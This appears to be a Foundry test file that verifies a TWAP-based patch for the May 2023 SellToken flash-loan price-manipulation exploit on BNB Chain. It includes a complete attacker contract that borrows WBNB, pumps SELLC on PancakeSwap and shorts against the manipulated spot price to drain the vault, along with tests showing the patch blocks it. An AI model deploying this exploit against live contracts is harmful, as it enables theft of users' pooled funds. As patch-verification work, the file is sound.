// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the SellToken (May 2023) spot-price short.
//
// The fix (patch/fix.diff): setTokenPrice and ShortStart checkpoint the Pancake pair's
// cumulative price; ShortStart prices the entry, and withdraw prices the exit and the
// tokens the vault sells, on a TWAP of at least 30 seconds since that checkpoint.
// ShortStart also reverts if the spot quote is more than 5% off the TWAP. The patched runtime in
// patch/runtime/<address>.hex is built by crypto-training's scripts/build-poc-patch.mjs
// and is the same code the EVM Playground runs in "Patched" mode.
//
// The Foundry attack waits the original 100 seconds, so the window is open and the
// pumped spot fails the 5% band ("price deviates from twap"). The Playground replays
// both loans at one timestamp, so the same open hits "oracle window" instead.
//
// Run: _shared/run_poc.sh 2023-05-SellToken_exp --match-path test/SellToken_patch.sol -vv

interface ISellTokenView {
    function setTokenPrice(address token) external;
    function ShortStart(address coin, address addr, uint256 terrace) external payable;
    function withdraw(address token) external;
    function Short(address user, address token)
        external
        view
        returns (address quote, address coin, uint256 bnb, uint256 tokenPrice, uint256 openedAt);
    function getToken2Price(address token, address bnbOrUsdt, uint256 amount) external view returns (uint256);
}

ISellTokenView constant SELL = ISellTokenView(0x57Db19127617B77c8abd9420b5a35502b59870D6);
address constant MINERALS = 0x8D190C70937493046a464440d28f126A4E42eF7f;

/// The DeFiHackLabs attack from test/SellToken_exp.sol, split so the test can warp
/// between the two flash loans the way testExp() does.
contract SellTokenAttacker {
    IDPPOracle constant ORACLE = IDPPOracle(0xFeAFe253802b77456B4627F8c2306a9CeBb5d681);
    ISellTokenView constant S_ROUTER = ISellTokenView(0x57Db19127617B77c8abd9420b5a35502b59870D6);
    IERC20 constant SELLC = IERC20(0xa645995e9801F2ca6e2361eDF4c2A138362BADe4);
    IPancakeRouter constant P_ROUTER = IPancakeRouter(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));
    IWBNB constant WBNB = IWBNB(payable(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c));

    function loanA() external {
        ORACLE.flashLoan(WBNB.balanceOf(address(ORACLE)), 0, address(this), bytes("a123456789012345678901234567890"));
    }

    function loanB() external {
        ORACLE.flashLoan(WBNB.balanceOf(address(ORACLE)), 0, address(this), bytes("abc"));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata data) external {
        uint256 balance = WBNB.balanceOf(address(this));
        if (data.length > 20) balance -= 10 ether;
        uint256 swapBalance = balance * 99 / 100;
        WBNB.withdraw(balance - swapBalance);

        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(SELLC);
        WBNB.approve(address(P_ROUTER), type(uint256).max);
        SELLC.approve(address(P_ROUTER), type(uint256).max);
        P_ROUTER.swapExactTokensForTokens(swapBalance, 0, path, address(this), block.timestamp + 1000);

        if (data.length > 20) {
            S_ROUTER.setTokenPrice(address(SELLC));
        } else {
            S_ROUTER.ShortStart{value: address(this).balance}(address(SELLC), address(this), 1);
        }

        path[0] = address(SELLC);
        path[1] = address(WBNB);
        P_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            SELLC.balanceOf(address(this)), 0, path, address(this), block.timestamp + 1000
        );

        if (data.length < 20) {
            S_ROUTER.withdraw(address(SELLC));
        }
        WBNB.deposit{value: address(this).balance}();
        WBNB.transfer(address(ORACLE), balance);
    }

    receive() external payable {}
}

contract SellTokenPatchTest is Test {
    IERC20 constant SELLC = IERC20(0xa645995e9801F2ca6e2361eDF4c2A138362BADe4);
    IWBNB constant WBNB = IWBNB(payable(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c));
    uint256 constant SEED = 10 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0x57db19127617b77c8abd9420b5a35502b59870d6.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 28_168_034);
    }

    function _applyPatch() internal {
        vm.etch(address(SELL), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _attacker() internal returns (SellTokenAttacker a) {
        a = new SellTokenAttacker();
        deal(address(WBNB), address(a), SEED);
    }

    /// Control: the unpatched exchange pays the vault's SELLC out against the manufactured drop.
    function test_vulnerable_vaultPaysManipulatedSpot() public {
        SellTokenAttacker a = _attacker();
        uint256 vaultBefore = SELLC.balanceOf(MINERALS);
        a.loanA();
        vm.warp(block.timestamp + 100);
        a.loanB();
        uint256 profit = WBNB.balanceOf(address(a)) - SEED;
        emit log_named_decimal_uint("vulnerable: WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: vault SELLC lost", vaultBefore - SELLC.balanceOf(MINERALS), 18);
        assertGt(profit, 3 ether, "vulnerable short should profit");
        assertLt(SELLC.balanceOf(MINERALS), vaultBefore, "vault SELLC should be sold");
    }

    /// The same two loans against the patched exchange: loan B reverts and the vault is untouched.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        SellTokenAttacker a = _attacker();
        uint256 vaultBefore = SELLC.balanceOf(MINERALS);
        a.loanA();
        uint256 wbnbAfterA = WBNB.balanceOf(address(a));
        emit log_named_decimal_uint("patched: WBNB after loan A", wbnbAfterA, 18);
        assertLt(wbnbAfterA, SEED, "loan A only pays the round-trip fee");
        vm.warp(block.timestamp + 100);
        vm.expectRevert("price deviates from twap");
        a.loanB();
        emit log_named_decimal_uint("patched: WBNB after reverted loan B", WBNB.balanceOf(address(a)), 18);
        emit log_named_decimal_uint("patched: vault SELLC", SELLC.balanceOf(MINERALS), 18);
        assertEq(WBNB.balanceOf(address(a)), wbnbAfterA, "reverted loan B must not change WBNB");
        assertEq(SELLC.balanceOf(MINERALS), vaultBefore, "vault SELLC must stay");
        (,, uint256 bnb,,) = SELL.Short(address(a), address(SELLC));
        assertEq(bnb, 0, "no short was opened");
    }

    /// An honest short still opens after the 30s window and closes on the TWAP, without a spot profit.
    function test_patched_honestShortSettlesOnTwap() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 1 ether);
        vm.startPrank(alice);
        SELL.setTokenPrice(address(SELLC));
        vm.warp(block.timestamp + 31);
        SELL.ShortStart{value: 0.1 ether}(address(SELLC), alice, 1);
        (,, uint256 bnb,,) = SELL.Short(alice, address(SELLC));
        assertGt(bnb, 0, "position opened");
        assertLt(bnb, 0.1 ether, "position is the 98% stake, not a leveraged quote");

        vm.expectRevert("oracle window");
        SELL.withdraw(address(SELLC));

        vm.warp(block.timestamp + 31);
        uint256 before = alice.balance;
        SELL.withdraw(address(SELLC));
        vm.stopPrank();

        (,, uint256 bnbAfter,,) = SELL.Short(alice, address(SELLC));
        emit log_named_decimal_uint("honest: BNB received on close", alice.balance - before, 18);
        assertEq(bnbAfter, 0, "position closed");
        assertGt(alice.balance, before + 0.05 ether, "close returns most of the stake");
        assertLt(alice.balance, before + 0.1 ether, "flat TWAP does not pay a profit");
    }

    /// A real, held price drop still pays the short: the exit TWAP sees the lower price.
    function test_patched_heldPriceDropPaysShort() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 1 ether);
        vm.startPrank(alice);
        SELL.setTokenPrice(address(SELLC));
        vm.warp(block.timestamp + 31);
        SELL.ShortStart{value: 0.1 ether}(address(SELLC), alice, 1);
        vm.stopPrank();
        (,, uint256 stake,,) = SELL.Short(alice, address(SELLC));

        // A seller dumps 2M SELLC right after the open and the price stays down.
        address seller = makeAddr("seller");
        deal(address(SELLC), seller, 2_000_000 ether);
        vm.startPrank(seller);
        SELLC.approve(0x10ED43C718714eb63d5aA57B78B54704E256024E, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(SELLC);
        path[1] = address(WBNB);
        IPancakeRouter(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E))
            .swapExactTokensForTokensSupportingFeeOnTransferTokens(
                SELLC.balanceOf(seller), 0, path, seller, block.timestamp + 1000
            );
        vm.stopPrank();

        vm.warp(block.timestamp + 600);
        uint256 before = alice.balance;
        vm.prank(alice);
        SELL.withdraw(address(SELLC));
        uint256 got = alice.balance - before;
        emit log_named_decimal_uint("held drop: stake", stake, 18);
        emit log_named_decimal_uint("held drop: BNB received on close", got, 18);
        assertGt(got, stake, "a short whose token really fell closes in profit");
        assertLt(got, stake * 2, "payout follows the held TWAP move (about 1.4x), not a manipulated spot");
    }
}
